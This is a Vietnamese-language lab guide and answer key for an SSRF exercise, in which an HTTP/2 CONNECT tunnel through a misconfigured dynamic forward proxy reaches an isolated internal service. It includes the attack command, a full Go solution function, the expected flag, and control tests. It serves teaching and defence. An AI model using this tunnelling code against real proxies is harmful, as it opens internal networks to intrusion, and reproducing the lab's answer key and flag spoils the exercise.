# CP2 — Tunnel tới dịch vụ nội bộ (SSRF)

## Sinh viên học được gì

- Vì sao một tunnel CONNECT "hợp lệ" lại trở thành **đường vào mạng nội bộ** —
  bản chất SSRF qua forward proxy.
- Lỗi nằm ở **cấu hình proxy** (không allowlist, không chặn RFC1918), không phải ở
  chỗ `internal-a` tự lộ ra ngoài.
- Cách dựng bằng chứng **so sánh hai chiều** để tách bạch "proxy mở đường" khỏi
  "dịch vụ nội bộ hớ hênh".

Kết thúc CP2 bạn phải trả lời được: *"vì sao gói tin của tôi tới được `internal-a`
trong khi `curl` trực tiếp thì không?"*

---

## 1. Xác nhận lỗ hổng — vì sao tunnel chạm được mạng cô lập

Lỗ hổng lõi ở đây là **điều kiện #3 + #4 cộng lại** (xem `victim/README.md`):

| Điều kiện | Ở đâu | Hệ quả |
| --- | --- | --- |
| Dynamic destination, không allowlist | `dynamic_forward_proxy` + `connect_matcher: {}` | proxy phân giải và nối tới **bất kỳ** `:authority` client gửi |
| Không lọc RFC1918 / egress | *vắng mặt* mọi destination filter | không chặn dải nội bộ `10/8`, `172.16/12`, `192.168/16` |

Vì sao điều này nguy hiểm: `dynamic_forward_proxy` **phân giải tên tại thời điểm
request** rồi mở TCP tới đó. Nó không có danh sách upstream cố định để đối chiếu.
Khi không ai gắn allowlist hay chặn private-range, tên `internal-a` mà client đặt
trong `:authority` được proxy ngoan ngoãn resolve và kết nối — dù `internal-a`
nằm trên mạng `internal: true` mà attacker **không có route tới**.

Nói cách khác: attacker mượn **vị trí mạng của proxy** (proxy nối được cả edge lẫn
internal) để với tay vào chỗ mình không tới được. Đó là định nghĩa của SSRF.

Chuẩn bị:

```bash
cd lab/lab09-http2-connect
./script.sh up
docker compose ps            # chờ proxy = healthy
```

> **Chạy các lệnh tấn công trong web terminal.** Mở `http://127.0.0.1:7681` → shell
> **bên trong container `attacker`** (`/app`). Gõ thẳng `client` / `curl` bên dưới,
> không cần `docker compose exec`. (`./script.sh up` phía trên là lệnh **host**.)

---

## 2. Payload — gửi gì qua tunnel và vì sao nó chạy

```bash
client -mode tunnel -target internal-a:80
```

Payload gồm **hai lớp lồng nhau**, và hiểu chỗ lồng này là hiểu cả kỹ thuật:

1. **Lớp ngoài (mở đường):** một `CONNECT internal-a:80`. Client chờ `:status
   200` — đó là lúc proxy báo "tunnel TCP tới internal-a:80 đã mở".
2. **Lớp trong (dùng đường):** ngay trên **chính stream đó**, client gửi một
   request HTTP/1.1 tối thiểu dưới dạng `DATA` frame:

   ```text
   GET / HTTP/1.1
   Host: internal-a
   Connection: close
   ```

Vì sao có tác dụng: sau khi CONNECT `200`, stream trở thành **ống byte trong
suốt** — proxy không còn diễn giải nội dung, chỉ chuyển tiếp byte tới
`internal-a:80`. Nên bất kỳ giao thức nào cũng chui vừa; ở đây ta nhét HTTP/1.1
để nói chuyện với web server nội bộ. Proxy đã resolve `:authority` = `internal-a`
và mở TCP cổng 80 trên mạng `internal` — không allowlist, không chặn RFC1918 nên
không có gì cản.

Output mong đợi kết thúc bằng:

```text
    <p>FLAG: LAB09{h2_connect_tunnel_reached_internal}</p>
```

### Đáp án — block `Tunnel` (CP2)

Nguồn đầy đủ: `attacker/attack_solution.go`. Mở CONNECT, chờ `:status 200`, gửi
GET dưới dạng **DATA** trên chính stream đó, rồi gom các DATA frame trả về tới khi
`StreamEnded()`. Trả lời PING trong lúc chờ để kết nối không chết.

```go
func (c *Conn) Tunnel(authority string) (string, error) {
	id := c.allocID()
	if err := c.writeConnect(id, authority); err != nil {
		return "", err
	}
	c.nc.SetReadDeadline(time.Now().Add(readTimeout))
	// Chờ response của CONNECT.
	for {
		f, err := c.fr.ReadFrame()
		if err != nil {
			return "", err
		}
		if mh, ok := f.(*http2.MetaHeadersFrame); ok && mh.StreamID == id {
			if mh.PseudoValue("status") != "200" {
				return "", fmt.Errorf("CONNECT failed: status %s", mh.PseudoValue("status"))
			}
			break
		}
		if rst, ok := f.(*http2.RSTStreamFrame); ok && rst.StreamID == id {
			return "", fmt.Errorf("CONNECT reset: %s", rst.ErrCode)
		}
	}
	req := "GET / HTTP/1.1\r\nHost: internal-a\r\nConnection: close\r\n\r\n"
	if err := c.fr.WriteData(id, false, []byte(req)); err != nil {
		return "", err
	}
	// Đọc response tunnel.
	var buf bytes.Buffer
	c.nc.SetReadDeadline(time.Now().Add(readTimeout))
	for {
		f, err := c.fr.ReadFrame()
		if err != nil {
			break
		}
		switch fr := f.(type) {
		case *http2.DataFrame:
			if fr.StreamID == id {
				buf.Write(fr.Data())
				if fr.StreamEnded() {
					return buf.String(), nil
				}
			}
		case *http2.RSTStreamFrame:
			if fr.StreamID == id {
				if buf.Len() > 0 {
					return buf.String(), nil
				}
				return "", fmt.Errorf("stream reset: %s", fr.ErrCode)
			}
		case *http2.PingFrame:
			if !fr.IsAck() {
				c.fr.WritePing(true, fr.Data)
			}
		}
	}
	if buf.Len() == 0 {
		return "", fmt.Errorf("no response data")
	}
	return buf.String(), nil
}
```

Nhớ thêm import `bytes` và `time`.

---

## 3. Kết quả — hai phép thử chứng minh "lỗi ở proxy"

Lấy được flag chưa đủ; phải chứng minh flag đến **qua proxy** chứ không phải vì
`internal-a` tự phơi ra. Dựng bằng chứng bằng hai phép thử đối nghịch.

**Phép thử A — đi qua proxy (phải thành công):** chính là payload ở mục 2, trả về
`LAB09{...}`.

**Phép thử B — đi thẳng, không qua proxy (phải thất bại):**

```bash
curl -s --max-time 4 http://internal-a/ \
  && echo REACHED-BAD || echo "blocked (good)"
```

Mong đợi: `blocked (good)` — `attacker` chỉ ở mạng `edge`, không có route/không
phân giải được `internal-a`, nên curl exit ≠ 0.

**Phép thử C — controlled capability:** công cụ phải từ chối đích ngoài
`attacker/targets.txt`, để chứng minh đây là lab có kiểm soát chứ không phải
scanner tuỳ tiện:

```bash
client -mode tunnel -target 8.8.8.8:53
```

```text
error: target "8.8.8.8:53" not in targets.txt (controlled capability: no arbitrary destinations)
```

| Kiểm tra | PASS cần thấy | Chứng minh điều gì |
| --- | --- | --- |
| Tunnel qua proxy (A) | trả `LAB09{...}` | proxy dẫn tới nội bộ |
| Trực tiếp attacker → internal-a (B) | fail (blocked) | attacker **không** tự tới được nội bộ |
| Đích ngoài danh sách (C) | bị từ chối | phạm vi công cụ có kiểm soát |

Đặt A cạnh B là bằng chứng quyết định: đường **duy nhất** tới nội bộ là qua tunnel
của proxy. Nếu chỉ có A, người ta có thể cãi "tại internal-a hở"; có thêm B thì
loại trừ khả năng đó.

---

## Bài nộp và kết luận

Nộp: raw output tunnel chứa flag (A), bằng chứng request trực tiếp thất bại (B),
bằng chứng client từ chối đích ngoài danh sách (C). Kết luận **giải thích nhân
quả**: đây là reach mạng nội bộ (SSRF) qua forward proxy HTTP/2 sai cấu hình —
`dynamic_forward_proxy` chấp nhận CONNECT tới đích động, không allowlist, không
chặn RFC1918 (điều kiện #3 + #4) — chứ không phải do dịch vụ nội bộ tự mở ra ngoài.
